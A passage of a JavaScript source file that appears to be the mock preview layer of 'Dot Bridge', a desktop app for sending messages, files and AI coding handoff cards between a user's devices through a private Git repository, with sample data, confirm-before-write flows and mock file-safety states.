    {from: laptop.id, to: desk.id, id: "a".repeat(64), seq: 1, at: "2026-01-02T12:00:00Z",
      body: "收到了。", read: true, delivery: "published", handoff_ready: false},
    {from: desk.id, to: laptop.id, id: "b".repeat(64), seq: 1, at: "2026-01-02T12:01:00Z",
      body: "请查收附件", read: false,
      delivery: "published", analysis_state: "ready", handoff_ready: true,
      analysis_error: null, prior_risk: null, analysis_notice: null,
      analysis: {risk_level: "low", suspicious_instructions: [], situation: "- 请我们查收附件", differs: "",
        said: "- 附件是周五用的清单", did: "", translated_title: "", translated_body: ""}}
  ];
  var resetBy = "新电脑";
  /* i18n-exempt-end */

  function mockFile(id, name, kind, state) {
    var reason = {
      risky: previewText("transfer.risky"),
      verify_failed: previewText("transfer.verification"),
      upload_failed: previewText("transfer.upload")
    };
    return {id: id, name: name, size: 5557452, kind: kind, state: state,
      progress: /^(uploading|downloading)$/.test(state) ? 37 : state === "waiting" ? 0 : 100,
      reason: reason[state] || "", notice: "", thumb: null, local: state === "saved"};
  }
  var projectChoices = {}, pendingProject;
  var mockProjects = ["group", "continue", "handoff", "user", "user"].map(function (source, i) {
    var name = ["field", "orchard", "journal", "garden", "moved"][i];
    return {id: "project-" + i, name: name, added_by: source, exists: i !== 4,
      path: (i === 1 ? "/demo/projects/" : "/demo/") + name, repo: i < 3 ? "Fern/" + name : null,
      last_used: new Date().toISOString()};
  });
  function projectTag(id) {
    var row = mockProjects.find(function (p) { return p.id === id; });
    return row && {name: row.name, repo: row.repo};
  }
  function thread(r, peer) { return (r.from === laptop.id ? r.to : r.from) === peer; }
  deviceLetters[1].project = projectTag("project-0");
  deviceLetters.push({id: "f".repeat(64), seq: 2, from: laptop.id, to: laptop.id, body: "备忘：整理项目资料",  // i18n: preview
    at: "2026-01-03T12:00:00Z", read: true, delivery: "published", project: projectTag("project-3")});
  var pendingCard, lastTarget = "codex";
  function addCard(id, to, card, state) {
    var row = {id: id, from: to === laptop.id ? desk.id : laptop.id, to: to, body: "", card: card,
      seq: deviceLetters.length + 10, at: new Date().toISOString(), delivery: "published",
      read: state === "continued", card_state: state, handoff_ready: state !== "sent", chain: []};
    var parent = deviceLetters.find(function (r) { return r.id === card.continues; });
    if (parent && parent.card) row.chain = parent.chain.concat({id: parent.id,
      device: parent.from === laptop.id ? laptop.name : desk.name, from_ai: parent.card.from_ai});
    if (state === "continued") {
      Object.assign(row, {continued_at: row.at, continued_by: lastTarget, handoffs: [{id: "rec-card-" + id.slice(0, 4),
        at: Date.parse(row.at) / 1000, target: lastTarget, label: HANDOFF_LABELS[lastTarget] || lastTarget, mode: "new",
        outcome: "prefilled", code: null, note: true}]});
    }
    if (state !== "sent") Object.assign(row, {analysis_state: "none", analysis: null, analysis_error: null,
      prior_risk: null, analysis_notice: "请核对交接单与代码是否一致"});  // i18n: preview
    row.project = {name: card.repo.split("/").pop(), repo: card.repo};
    deviceLetters.push(row);
    return row;
  }
  var sampleCard = {repo: "Fern/orchard", branch: "feature/fruit", commit: "c".repeat(40),
    from_ai: "Claude Code", done: ["完成果树筛选"], unfinished: ["导出功能"], next: ["补充测试"], notes: []};  // i18n: preview
  addCard("c".repeat(64), laptop.id, sampleCard, "continued");
  addCard("d".repeat(64), desk.id, Object.assign({}, sampleCard, {from_ai: "Codex", continues: "c".repeat(64),
    done: ["完成导出功能"], unfinished: [], next: ["核对表头"]}), "sent");  // i18n: preview
  addCard("e".repeat(64), laptop.id, Object.assign({}, sampleCard, {from_ai: "Antigravity", continues: "d".repeat(64),
    done: ["核对表头"], unfinished: ["回归测试"], notes: ["使用示例数据"]}), "pending");  // i18n: preview

  deviceLetters[1].files = [
    ["waiting", "intro.mp4", "video"], ["downloading", "voice.m4a", "audio"],
    ["scanning", "report.md", "document"], ["saved", "photo.png", "image"],
    ["risky", "report.pdf.exe", "executable"], ["verify_failed", "notes.zip", "archive"],
    ["cloud_deleted", "demo.pptx", "presentation"], ["local_deleted", "data.csv", "spreadsheet"]
  ].map(function (f, i) { return mockFile("in-" + i, f[1], f[2], f[0]); });
  ["uploading", "sending", "sent", "upload_failed"].forEach(function (state, i) {
    deviceLetters.push({id: "out-" + i, seq: i + 2, at: "2026-01-02T12:0" + (i + 2) + ":00Z",
      from: laptop.id, to: desk.id, body: "", read: false, handoff_ready: false,
      delivery: state === "sent" ? "published" : state === "upload_failed" ? "failed" : "pending",
      files: [mockFile("out-file-" + i, "sample-" + i + ".json", "code", state)]});
  });

  function mockFiles() {
    return deviceLetters.flatMap(function (m) { return m.files || []; });
  }

  // What the preview has written: the session hook of the sample folder; CLAUDE.local.md and the global files only
  // while their settings are on (both on until turned off, as the backend has them).
  var MOCK_GLOBAL_FILES = ["/demo/.claude/CLAUDE.md", "/demo/.codex/AGENTS.md", "/demo/.gemini/GEMINI.md"];
  function instructionFiles() {
    var paths = ["/demo/project/.claude/settings.local.json"];
    if (setupMock.project_instructions !== false) paths.push("/demo/project/CLAUDE.local.md");
    if (setupMock.global_instructions !== false) paths = paths.concat(MOCK_GLOBAL_FILES);
    return paths.sort();
  }

  var mockOwnWords = {};
  function mockWords() {
    var defaults = { new: previewText("preview.handoff_words_new"), running: "" };
    function now(kind) { return mockOwnWords[kind] === undefined ? defaults[kind] : mockOwnWords[kind]; }
    return { text: { new: now("new"), running: now("running") }, "default": defaults, max: 1000,
      line: { new: previewText("preview.handoff_words_line", { words: "{words}", path: "{path}" }),
        running: previewText("preview.handoff_words_line_open", { words: "{words}", path: "{path}" }) },
      wrap: previewText("preview.handoff_words_wrap", { words: "{words}" }) };
  }

  function mockGlobalPreview() {
    return { files: MOCK_GLOBAL_FILES.slice(), in_git: [], linked: [], confirm: "mock-confirm",
      body: "<!-- BEGIN Dot Bridge -->\n" + previewText("preview.global_rules_sample") + "\n<!-- END Dot Bridge -->\n" };
  }

  function deviceStatus() {
    var warnings = {reset: previewText("preview.device_reset_warning", { name: resetBy }),
      removed: previewText("preview.device_removed_warning"), alarm: previewText("preview.device_alarm_warning"),
      rejected: previewText("preview.device_rejected_warning"), expired: previewText("preview.device_expired_warning")};
    var active = deviceMode === "active";
    var list = deviceMode === "disabled" ? [] : deviceMembers;
    return {ok: true, status: deviceMode, warning: warnings[deviceMode] || "", default_name: "Notebook",
      project_instructions_status: DotBridgeI18n.message("transfer", "project_rules", null, setupMock.language),
      project_instructions_files: instructionFiles(),
      default_repository: "dot-bridge-remote-control", key: list.length ? deviceKey : null, me: list.length ? laptop.id : null,
      code: deviceMode === "waiting" ? deviceCode : null, tail: list.length ? deviceTail : null,
      requests: active ? deviceRequests : [], synced_at: list.length ? deviceRequest.at : null,
      notices: active && !deviceNoticeDismissed ? [previewText("preview.device_dropped_notice")] : [],
      notice_ids: active && !deviceNoticeDismissed ? ["mock-notice"] : [],
      devices: list.map(function (m) {
        var messages = deviceLetters.filter(function (r) { return active && thread(r, m.id); })
          .sort(function (a, b) { return b.at.localeCompare(a.at) || b.seq - a.seq; });
        var last = messages[0];
        return Object.assign({}, m, {local: m.id === laptop.id, last_activity: deviceRequest.at,
          last_at: last ? last.at : null, last_preview: last ? (last.body || last.card?.repo || last.files?.[0]?.name || "").slice(0, 100) : "",
          unread: messages.filter(function (r) { return r.from !== laptop.id && r.to === laptop.id && !r.read; }).length});
      }).sort(function (a, b) { return (b.last_at || "").localeCompare(a.last_at || "") || a.name.localeCompare(b.name); })};
  }

  function deviceWrite(start, action, values, hash, confirmed, confirm) {
    var method = "client_devices_" + (start ? "start_" : "") + (confirm ? "confirm" : "preview");
    if (isPywebviewPresent()) return callApi(method, confirm ? [action, values, hash, confirmed] : [action, values]);
    var initial = ["enable", "join", "reset"].includes(action);
    if (!initial && (start || deviceMode !== "active" ||
        !["approve", "reject", "rename", "remove", "send", "handoff"].includes(action)))
      return Promise.resolve({ok: false, error: previewText("preview.device_action_invalid")});
    var item = deviceLetters.find(function (r) { return r.id === values.id; });
    var member = deviceMembers.find(function (m) { return m.id === values.id; });
    var request = deviceRequests.find(function (m) { return m.id === values.id; });
    if (["approve", "reject"].includes(action) && (!request || request.request_hash !== values.request_hash))
      return Promise.resolve({ok: false, error: previewText("preview.preview_again")});
    if (action === "approve" && values.code !== deviceCode.replace(" ", ""))
      return Promise.resolve({ok: false, error: previewText("preview.device_code_wrong")});
    var identity = JSON.stringify([action, values]);
    if (!confirm) {
      var token = (++previewCounter).toString(16).padStart(64, "0");
      deviceReceipt = {hash: token, identity: identity};
      var sender = item && deviceMembers.find(function (m) { return m.id === item.from; });
      var recipient = item && deviceMembers.find(function (m) { return m.id === item.to; });
      var result = {ok: true, action: action, key: deviceKey, me: laptop.id, tail: deviceTail,
        preview_hash: token, name: values.name, target: values.target || member, request: request,
        devices: deviceMembers, id: values.id, sender: sender, analysis: item && item.analysis,
        raw: sender && recipient && (sender.name + " → " + recipient.name + "\n\n" + item.body)};
      if (action === "enable") Object.assign(result, {private: true, visibility: previewText("preview.device_repo_visibility"),
        files: [".bridge/DEVICES", ".bridge/devices/log.jsonl"]});
      if (action === "handoff" && item) {
        Object.assign(result, { goal: "brief", targets: mockDrawerTargets(),
          workspace: mockDeviceFolder, workspace_state: mockDeviceFolder ? "linked" : "missing" });
      }
      if (action === "reset") result.warning = previewText("preview.device_reset_all_warning");
      if (action === "send") {
        result.warnings = [];
        result.recipient = deviceMembers.find(function (m) { return m.id === values.to; });
        result.envelope = {from: laptop.id, to: values.to, body: values.body, seq: deviceLetters.length + 1};
      }
      deviceReceipt.envelope = result.envelope;
      return Promise.resolve(result);
    }
    if (confirmed !== true || !deviceReceipt || hash !== deviceReceipt.hash || identity !== deviceReceipt.identity)
      return Promise.resolve({ok: false, error: previewText("preview.preview_again")});
    var envelope = deviceReceipt.envelope;
    deviceReceipt = null;
    if (action === "join") deviceMode = "waiting";
    if (action === "enable" || action === "reset") {
      deviceMode = "active";
      deviceMembers = [laptop];
      deviceRequests = [];
      deviceLetters = [];
    }
    if (["enable", "join", "reset"].includes(action)) laptop.name = values.name || "Notebook";
    if (action === "rename" && member) member.name = values.name;
    if (action === "remove") {
      deviceMembers = deviceMembers.filter(function (m) { return m !== member; });
      if (member === laptop) deviceMode = "removed";
    }
    if (action === "approve" && request) deviceMembers.push(request);
    if (["approve", "reject"].includes(action))
      deviceRequests = deviceRequests.filter(function (m) { return m !== request; });
    if (action === "send") deviceLetters.push(Object.assign({}, envelope, {id: hash, seq: deviceLetters.length + 1,
      from: laptop.id, at: new Date().toISOString(), delivery: "pending", read: false}));
    if (action === "handoff") {
      var chosen = mockDrawerTargets().options.find(function (o) { return o.id === values.target; });
      var handed = chosen ? mockHandoffOutcome(chosen, mockDeviceFolder)
        : { outcome: "failed", code: "target_missing", error: previewText("preview.handoff_target_unavailable") };
      if (item && chosen) {
        item.handoffs = (item.handoffs || []).concat([{ id: "rec-" + (++mockHandoffCounter), at: Date.now() / 1000,
          target: chosen.id, label: chosen.label, mode: chosen.modes[0], outcome: handed.outcome,
          code: handed.code || null, note: handed.outcome !== "failed" }]);
      }
      var receipted = Boolean(item && mockAiGotIt(handed.outcome) && !item.read);
      if (receipted) item.read = true;
      return Promise.resolve(Object.assign({ok: handed.outcome !== "failed", queued: false, groups: [],
        launched: mockAiGotIt(handed.outcome), read: receipted}, handed));
    }
    if (action === "send") return Promise.resolve({ok: true, queued: true, launched: false});
    return Promise.resolve(deviceStatus());
  }

  function mockDeviceTarget(peer) {
    var member = deviceMembers.find(function (m) { return m.id === peer; });
    if (deviceMode !== "active" || !member) return null;
    return { device: peer, label: member.name };
  }

  var mockStages = new Map();
  var mockStageId = 0;
  var DotBridgeData = {
    // Menu placement needs the same pixel lengths as the stylesheet.
    themePx: function (name) {
      var style = window.getComputedStyle(document.documentElement);
      return parseFloat(style.getPropertyValue(name)) || 0;
    },
    DEVICE_TARGET_KEY: DEVICE_TARGET_KEY,
    openDeviceChat: function (peer) {
      if (isPywebviewPresent()) return callApi("open_device_chat", [peer]);
      var target = mockDeviceTarget(peer);
      if (!target) {
        return Promise.resolve({ ok: false, error: previewText("preview.device_id_invalid") });
      }
      writeDeviceTarget(peer);
      mockState.chat_open = true;
      return Promise.resolve(Object.assign({ ok: true }, target));
    },
    devicesStatus: function () {
      return isPywebviewPresent() ? callApi("client_devices_status", []) : Promise.resolve(deviceStatus());
    },
    // The preview has no remote groups: what they show comes from other computers.
    remoteStatus: function () {
      return isPywebviewPresent() ? callApi("client_remote_status", []) : Promise.resolve({ok: true, groups: [], paused: false});
    },
    remoteMessages: function (group) {
      return isPywebviewPresent() ? callApi("client_remote_messages", [group]) : Promise.resolve({ok: true, messages: []});
    },
    remoteSessions: function (group) {
      return isPywebviewPresent() ? callApi("client_remote_sessions", [group])
        : Promise.resolve({ok: true, taking: false, sessions: [], chosen: "", open: true, ai: "claude", names: ["Claude Code"]});
    },
    remoteChange: function (action, values) {
      return isPywebviewPresent() ? callApi("client_remote_change", [action, values])
        : Promise.resolve({ok: false, error: DotBridgeI18n.T("mock.api_unavailable")});
    },
    devicesDismissNotice: function (id) {
      if (isPywebviewPresent()) return callApi("client_devices_dismiss_notice", [id]);
      if (id === "mock-notice") deviceNoticeDismissed = true;
      return Promise.resolve({ok: true});
    },
    devicesDiscover: function () {
      if (isPywebviewPresent()) return callApi("client_devices_discover", []);
      if (deviceMode !== "disabled") return Promise.resolve(Object.assign(deviceStatus(), {repositories: []}));
      return Promise.resolve({ok: true, account: "Fern", repositories: [{key: deviceKey, tail: deviceTail, devices: deviceMembers}]});
    },
    devicesStartPreview: function (action, values) { return deviceWrite(true, action, values); },
    devicesStartConfirm: function (action, values, hash, confirmed) {
      return deviceWrite(true, action, values, hash, confirmed, true);
    },
    devicesPreview: function (action, values) { return deviceWrite(false, action, values); },
    devicesConfirm: function (action, values, hash, confirmed) {
      return deviceWrite(false, action, values, hash, confirmed, true);
    },
    projectsList: function () {
      return isPywebviewPresent() ? callApi("client_projects_list", []) : Promise.resolve({ok: true, projects: mockProjects});
    },
    projectAdd: function (path, hash, confirmed) {
      if (isPywebviewPresent()) return callApi("client_project_add", [path, hash || null, confirmed === true]);
      if (!hash) {
        pendingProject = {ok: true, preview_hash: (++previewCounter).toString(16).padStart(64, "0"),
          project: {id: "user-" + previewCounter, path: path, name: path.split(/[\\/]/).pop(), repo: null, added_by: "user"}};
        return Promise.resolve(pendingProject);
      }
      if (!confirmed || pendingProject?.preview_hash !== hash || pendingProject.project.path !== path) return Promise.resolve({ok: false});
      var project = Object.assign({last_used: new Date().toISOString(), exists: true}, pendingProject.project);
      pendingProject = null;
      mockProjects.push(project);
      return Promise.resolve({ok: true, project: project});
    },
    projectRemove: function (id) {
      if (isPywebviewPresent()) return callApi("client_project_remove", [id]);
      mockProjects = mockProjects.filter(function (p) { return p.id !== id; });
      Object.keys(projectChoices).forEach(function (k) { if (projectChoices[k] === id) delete projectChoices[k]; });
      return Promise.resolve({ok: true});
    },
    projectOpen: function (id) {
      return isPywebviewPresent() ? callApi("client_project_open", [id]) :
        Promise.resolve({ok: mockProjects.some(function (p) { return p.id === id && p.exists; })});
    },
    deviceProjectGet: function (peer) {
      return isPywebviewPresent() ? callApi("client_device_project_get", [peer]) :
        Promise.resolve({ok: true, project_id: projectChoices[peer] || null});
    },
    deviceProjectSet: function (peer, id) {
      if (isPywebviewPresent()) return callApi("client_device_project_set", [peer, id || null]);
      projectChoices[peer] = id;
      return Promise.resolve({ok: true, project_id: id || null});
    },
    uninstallSummary: function () {
      return Promise.resolve({kept: ["Fern/journal"], residue: [{path: "/demo/.claude/CLAUDE.md", reason: previewText("transfer.marker")}]});
    },
    deviceCardPreview: function (device, json, path, mode, repo) {
      if (isPywebviewPresent()) return callApi("client_device_card_preview", [device, json, path || null, mode || null, repo || null]);
      var card;
      try { card = typeof json === "string" ? JSON.parse(json) : json; } catch (_) { card = null; }
      if (card && !card.repo && ["done","unfinished","next","notes"].every(function (k) { return Array.isArray(card[k]); })) {
        path = path || "/demo/garden";
        if (!mode) return Promise.resolve({ok: true, folder: path, code: "needs_choice", needs_choice: true, recommended: "new",
          options: ["new", "shared", "existing"]});
        if (!["new","shared","existing"].includes(mode) || (mode === "existing" && !repo)) return Promise.resolve({ok: false});
        var name = path.split(/[\\/]/).pop(), slug = name.replace(/[^a-z0-9_-]/ig, "-");
        var key = mode === "new" ? "Fern/" + slug : mode === "shared" ? deviceKey : repo;
        var branch = mode === "new" ? "main" : (mode === "shared" ? "projects/" : "dotbridge/") + slug;
        var hits = /blocked|secret/i.test(path) ? [previewText("transfer.secret")] : [];
        var message = previewText("transfer.archive") + new Date().toISOString();
        var plan = {ok: !hits.length, mode: mode, folder: path, repo: key, private: true, orphan: mode !== "new",
          branch: branch, init: true, ignore: true, push: true, files_count: 2, total_size: 512,
          top_level: {"config.txt": 1, ".gitignore": 1}, scan: {ok: !hits.length, hits: hits, bytes: 512},
          steps: ["git init -b main", previewText("transfer.write_ignore"),
            mode === "new" ? previewText("transfer.create_repo", {repo: key}) : previewText("transfer.orphan", {branch: branch}),
            previewText("transfer.origin", {repo: key}), message, previewText("transfer.scan"),
            previewText("transfer.push", {branch: branch}), previewText("transfer.send_card")], commit_message: message};
        if (hits.length) return Promise.resolve(Object.assign(plan, {code: "scan_blocked", blocked: true, error: previewText("transfer.blocked")}));
        pendingCard = Object.assign(plan, {device: desk, project: {name: name, repo: key}, files: [], body: "",
          card: Object.assign({from_ai: "AI"}, card, {repo: key, branch: branch, commit: null}),
          preview_hash: (++previewCounter).toString(16).padStart(64, "0")});
        return Promise.resolve(pendingCard);
      }
      if (!card || !card.repo || !card.branch || !/^[a-f0-9]{40}$/.test(card.commit) ||
          !["done","unfinished","next","notes"].every(function (k) { return Array.isArray(card[k]); }) ||
          Object.keys(card).some(function (k) { return !Object.hasOwn(sampleCard, k) && k !== "continues"; }))
        return Promise.resolve({ok: false, error: previewText("transfer.invalid")});
      pendingCard = {ok: true, device: desk, card: Object.assign({from_ai: "AI"}, card),
        body: "", files: [], preview_hash: (++previewCounter).toString(16).padStart(64, "0")};
      return Promise.resolve(pendingCard);
    },
    deviceCardConfirm: function (hash) {
      if (isPywebviewPresent()) return callApi("client_device_card_confirm", [hash]);
      if (!pendingCard || pendingCard.preview_hash !== hash) return Promise.resolve({ok: false, error: previewText("transfer.retry")});
      if (!pendingCard.card.commit) pendingCard.card.commit = "b".repeat(40);
      var sent = addCard(mockHexHash(hash), desk.id, pendingCard.card, "sent");
      if (pendingCard.project) sent.project = pendingCard.project;
      pendingCard = null;
      return Promise.resolve({ok: true, task_id: hash, status: "delivered", queued: false});
    },
    // A card's dialog: the TargetView of every handoff, with an API that is set up listed last (advice only).
    deviceCardContinueOptions: function (id) {
      if (isPywebviewPresent()) return callApi("client_device_card_continue_options", [id]);
      var view = mockDrawerTargets();
      setupMock.providers.forEach(function (p) {
        if (p.configured) view.options.push({id: p.id, label: p.label, kind: "api", folder: "no", modes: ["advice"],
          logged_in: null, host: new URL(p.base_url).hostname});
      });
      return Promise.resolve({ok: true, targets: view, workspace: "/demo/projects/orchard"});
    },
    deviceCardContinue: function (id, target, workspace, hash, confirmed) {
      if (isPywebviewPresent()) return callApi("client_device_card_continue", [id, target, workspace, hash || null, confirmed === true]);
      var row = deviceLetters.find(function (r) { return r.id === id && r.card && r.to === laptop.id; });
      var api = setupMock.providers.find(function (p) { return p.id === target && p.configured; });
      if (!row || (!api && /bad|wrong|dirty/i.test(workspace || ""))) return Promise.resolve({ok: false, error: previewText("transfer.workspace")});
      var key = JSON.stringify([id, target, api ? null : workspace]);
      if (!hash) {
        deviceReceipt = {hash: (++previewCounter).toString(16).padStart(64, "0"), identity: key};
        return Promise.resolve(Object.assign({ok: true, id: id, target: target, workspace: api ? null : workspace,
          card: row.card, raw: JSON.stringify(row.card), preview_hash: deviceReceipt.hash}, api ? {host: new URL(api.base_url).hostname} : {}));
      }
      if (!confirmed || !deviceReceipt || hash !== deviceReceipt.hash || key !== deviceReceipt.identity)
        return Promise.resolve({ok: false, error: previewText("transfer.retry")});
      deviceReceipt = null;
      var option = api ? {label: api.label, kind: "api"}
        : mockDrawerTargets().options.find(function (o) { return o.id === target; }) || {label: target, kind: "app"};
      var outcome = api ? {outcome: "advised"} : mockHandoffOutcome(option, workspace);
      var at = Date.now() / 1000;
      row.handoffs = (row.handoffs || []).concat([{id: "rec-" + (++mockHandoffCounter), at: at, target: target,
        label: option.label, mode: api ? "advice" : option.kind === "file" ? "folder" : option.kind === "clipboard" ? "clipboard" : "new",
        outcome: outcome.outcome, code: outcome.code || null, note: outcome.outcome !== "failed"}]);
      if (outcome.outcome !== "failed" && !api) {
        lastTarget = target;
        Object.assign(row, {card_state: "continued", continued_at: new Date(at * 1000).toISOString(), continued_by: target});
      }
      return Promise.resolve(Object.assign({ok: outcome.outcome !== "failed", queued: false, groups: [],
        launched: outcome.outcome === "prefilled" || outcome.outcome === "started"}, outcome,
        api ? {response: previewText("preview.device_api_reply")} : {}));
    },
    deviceStageBegin: function (name, size) {
      if (isPywebviewPresent()) return callApi("client_device_stage_begin", [name, size]);
      var id = String(++mockStageId);
      mockStages.set(id, { name: name, size: size, offset: 0 });
      return Promise.resolve({ ok: true, stage_id: id });
    },
    deviceStageChunk: function (id, offset, data) {
      if (isPywebviewPresent()) return callApi("client_device_stage_chunk", [id, offset, data]);
      var stage = mockStages.get(id);
      if (!stage || stage.offset !== offset) return Promise.resolve({ ok: false });
      stage.offset += atob(data).length;
      return Promise.resolve({ ok: stage.offset <= stage.size });
    },
    deviceStageFinish: function (id, sha256) {
      if (isPywebviewPresent()) return callApi("client_device_stage_finish", [id, sha256 || null]);
      var stage = mockStages.get(id);
      if (!stage || stage.offset !== stage.size) return Promise.resolve({ ok: false });
      mockStages.delete(id);
      return Promise.resolve({ ok: true, path: "/mock/uploads/" + stage.name });
    },
    deviceStageCancel: function (id) {
      if (isPywebviewPresent()) return callApi("client_device_stage_cancel", [id]);
      mockStages.delete(id);
      return Promise.resolve({ ok: true });
    },
    devicePickFiles: function () {
      if (isPywebviewPresent()) {
        return waitForPywebviewApi().then(function (api) {
          var fn = api && (api.client_device_pick_files || api.device_pick_files || api.choose_files);
          if (typeof fn !== "function") {
            return { ok: false, unavailable: true, files: [] };
          }
          try {
            return Promise.resolve(fn.call(api)).then(function (res) {
              if (!res || typeof res !== "object") return { ok: false, files: [] };
              return res;
            }, function (err) {
              return { ok: false, error: (err && err.message) || String(err || ""), files: [] };
            });
          } catch (err) {
            return { ok: false, error: (err && err.message) || String(err || ""), files: [] };
          }
        });
      }
      return Promise.resolve({ ok: false, fallback: true, files: [] });
    },
    deviceChooseFolder: function (initialPath) {
      if (isPywebviewPresent()) {
        return waitForPywebviewApi().then(function (api) {
          var fn = api && (api.client_devices_choose_folder || api.client_choose_folder || api.setup_choose_folder);
          if (typeof fn !== "function") {
            return { ok: false, unavailable: true, path: null };
          }
          try {
            return Promise.resolve(initialPath ? fn.call(api, initialPath) : fn.call(api)).then(function (res) {
              if (!res || typeof res !== "object") return { ok: false, path: null };
              if (res.ok === false) return { ok: false, path: null, error: res.error || "" };
              var picked = (typeof res.path === "string" && res.path.trim()) ? res.path.trim() : null;
              return { path: picked };
            }, function (err) {
              return { ok: false, path: null, error: (err && err.message) || String(err || "") };
            });
          } catch (err) {
            return { ok: false, path: null, error: (err && err.message) || String(err || "") };
          }
        });
      }
      var mockPath = (typeof initialPath === "string" && initialPath.trim()) ? initialPath.trim() : "/demo/Fern/orchard";
      return Promise.resolve({ path: mockPath });
    },
    deviceChooseSavePath: function (defaultName) {
      if (isPywebviewPresent()) {
        return waitForPywebviewApi().then(function (api) {
          var fn = api && (api.client_device_choose_save_path || api.choose_save_path);
          if (typeof fn !== "function") {
            return { ok: false, unavailable: true, path: null };
          }
          try {
            return Promise.resolve(fn.call(api, defaultName || "")).then(function (res) {
              if (!res || typeof res !== "object") return { ok: false, path: null };
              if (res.ok === false) return { ok: false, path: null, error: res.error || "" };
              var picked = (typeof res.path === "string" && res.path.trim()) ? res.path.trim() : null;
              return { path: picked };
            }, function (err) {
              return { ok: false, path: null, error: (err && err.message) || String(err || "") };
            });
          } catch (err) {
            return { ok: false, path: null, error: (err && err.message) || String(err || "") };
          }
        });
      }
      return Promise.resolve({ ok: false, unavailable: true, path: null });
    },
    deviceSaveScreenshot: function (name, dataUrl) {
      if (isPywebviewPresent()) {
        return waitForPywebviewApi().then(function (api) {
          var fn = api && (api.client_device_save_screenshot || api.save_clipboard_image);
          if (typeof fn !== "function") {
            return { ok: false, unavailable: true, path: null };
          }
          try {
            return Promise.resolve(fn.call(api, name, dataUrl)).then(function (res) {
              return res && typeof res === "object" ? res : { ok: false, path: null };
            }, function (err) {
              return { ok: false, path: null, error: (err && err.message) || String(err || "") };
            });
          } catch (err) {
            return { ok: false, path: null, error: (err && err.message) || String(err || "") };
          }
        });
      }
      return Promise.resolve({ ok: true, path: "/mock/screenshots/" + String(name || "screenshot.png") });
    },
    deviceFileAction: function (id, action, path, confirmed) {
      if (isPywebviewPresent()) return callApi("client_device_file_action", [id, action, path || null, confirmed === true]);
      var file = mockFiles().find(function (f) { return f.id === id; });
      if (!file || (action === "keep_anyway" && !confirmed)) return Promise.resolve({ok: false});
      if (["open", "reveal", "save_as"].includes(action) && !file.local) {
        return Promise.resolve({
          ok: false,
          error: previewText("transfer.missing")
        });
      }
      var next = {retry: "uploading", cancel: "cancelled", keep_anyway: "saved", discard: "discarded", redownload: "downloading"}[action];
      if (next) Object.assign(file, mockFile(id, file.name, file.kind, next));
      return Promise.resolve({ok: true});
    },
    deviceFilesList: function () {
      if (isPywebviewPresent()) return callApi("client_device_files_list", []);
      var rows = deviceLetters.flatMap(function (m) {
        return m.delivery !== "published" ? [] : (m.files || []).filter(function (f) {
          return f.state !== "cloud_deleted";
        }).map(function (f) { return Object.assign({sender: m.from, to: m.to, at: m.at}, f); });
      });
      return Promise.resolve({ok: true, files: rows, total: rows.reduce(function (n, f) { return n + f.size; }, 0)});
    },
    deviceFilesDelete: function (ids, hash, confirmed) {
      if (isPywebviewPresent()) return callApi("client_device_files_delete", [ids, hash || null, confirmed === true]);
      var files = mockFiles().filter(function (f) { return ids.includes(f.id); });
      if (!hash) {
        deviceReceipt = {identity: JSON.stringify(ids), hash: (++previewCounter).toString(16).padStart(64, "0")};
        return Promise.resolve({ok: true, files: files, preview_hash: deviceReceipt.hash,
          warning: previewText("transfer.delete_warning")});
      }
      if (!confirmed || !deviceReceipt || deviceReceipt.hash !== hash || deviceReceipt.identity !== JSON.stringify(ids))
        return Promise.resolve({ok: false});
      deviceReceipt = null;
      files.forEach(function (f) { f.state = "cloud_deleted"; });
      return Promise.resolve({ok: true});
    },
    // Read at once: the backend's receipt goes out at once, in the preview it has.
    devicesMarkRead: function (id) {
      if (isPywebviewPresent()) return callApi("client_devices_mark_read", [id]);
      var item = deviceLetters.find(function (r) { return r.id === id && r.to === laptop.id && !r.read; });
      if (deviceMode !== "active" || !item) return Promise.resolve({ok: false, error: previewText("preview.device_message_changed")});
      item.read = true;
      return Promise.resolve({ok: true, queued: true, launched: false});
    },
    devicesSend: function (values) {
      if (isPywebviewPresent()) return callApi("client_devices_send", [values]);
      if (!mockDeviceTarget(values.to) || values.me !== laptop.id || values.tail !== deviceTail ||
          (!values.body && !(values.files || []).length) || Object.keys(values).some(function (k) { return !["to","me","tail","files","body","project_id"].includes(k); })) {
        return Promise.resolve({ok: false, error: previewText("preview.device_message_changed")});
      }
      var id = (++previewCounter).toString(16).padStart(64, "0");
      var kindMap = {
        image: "jpg jpeg png gif bmp webp heic tif tiff avif ico",
        audio: "m4a mp3 aac flac wav ogg opus",
        video: "mp4 webm mov avi mkv m4v",
        document: "pdf docx odt txt md rtf epub",
        spreadsheet: "csv tsv xlsx ods",
        presentation: "pptx odp",
        archive: "zip rar 7z gz tar tgz bz2 xz",
        code: "py rb go rs cpp h java ts css json xml yaml yml toml sql c swift kt lua jsx tsx",
        executable: "exe msi bat cmd ps1 vbs js jar scr lnk app pkg dmg sh"
      };
      function mockKind(fname) {
        var ext = String(fname || "").toLowerCase().split(".").pop();
        var keys = Object.keys(kindMap);
        for (var k = 0; k < keys.length; k += 1) {
          if (kindMap[keys[k]].split(" ").indexOf(ext) !== -1) return keys[k];
        }
        return "other";
      }
      if ("project_id" in values) projectChoices[values.to] = values.project_id;
      deviceLetters.push({id: id, seq: deviceLetters.length + 1, from: laptop.id, to: values.to,
        project: projectTag(values.project_id),
        body: values.body,
        files: (values.files || []).map(function (path, i) {
          var fname = String(path || "").split(/[\\/]/).pop() || ("file-" + i);
          return mockFile(id + "-" + i, fname, mockKind(fname), "uploading");
        }),
        at: new Date().toISOString(), delivery: "pending", read: values.to === laptop.id});
      return Promise.resolve({ok: true, queued: true, job: id, launched: false, groups: []});
    },
    devicesMessages: function (peer, project) {
      if (isPywebviewPresent()) return callApi("client_devices_messages", [peer, project || "all"]);
      if (deviceMode !== "active") return Promise.resolve({ok: false, error: previewText("transfer.disabled")});
      return Promise.resolve({ok: true, messages: deviceLetters.filter(function (r) {
        if (!thread(r, peer)) return false;
        if (!project || project === "all") return true;
        if (project === "none") return !r.project;
        return r.project?.name === (projectTag(project)?.name || project);
      })});
    },
    language: getQueryParam("lang") || mockState.language || "zh",
    startCard: function (refresh) {
      // Static texts in the page language before the card is shown; the handshake may change it again.
      DotBridgeI18n.setLang(DotBridgeData.language);
      return new Promise(function (resolve) {
        DotBridgeData.onReady(function () {
          Promise.resolve(refresh()).then(function () { resolve(true); });
        });
      });
    },

    stageCard: function () {
      if (windowsCard) return;
      var motion = newCardMotion(true);
      motion.pause();
      motion.currentTime = 0;
    },

    animateCard: function (opened) {
      if (windowsCard) return Promise.resolve({});
